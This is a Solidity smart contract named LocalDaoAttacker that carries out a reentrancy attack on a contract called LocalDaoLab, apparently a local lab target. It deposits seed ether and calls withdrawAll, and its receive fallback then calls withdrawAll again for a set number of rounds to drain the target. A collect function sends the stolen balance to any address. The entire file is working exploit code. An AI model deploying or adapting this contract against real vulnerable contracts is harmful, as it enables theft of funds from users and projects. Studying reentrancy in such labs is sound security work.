// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import {LocalDaoLab} from "./LocalDaoLab.sol";

contract LocalDaoAttacker {
    LocalDaoLab public immutable dao;
    uint256 public rounds;
    uint256 public roundsUsed;

    constructor(LocalDaoLab _dao) {
        dao = _dao;
    }

    function setRounds(uint256 newRounds) external {
        rounds = newRounds;
    }

    function attack() external payable {
        require(msg.value > 0, "seed required");
        roundsUsed = 0;

        dao.deposit{value: msg.value}();
        dao.withdrawAll();
    }

    receive() external payable {
        if (roundsUsed < rounds && address(dao).balance >= msg.value) {
            roundsUsed++;
            dao.withdrawAll();
        }
    }

    function collect(address payable to) external {
        to.transfer(address(this).balance);
    }

    function attackerBalance() external view returns (uint256) {
        return address(this).balance;
    }
}
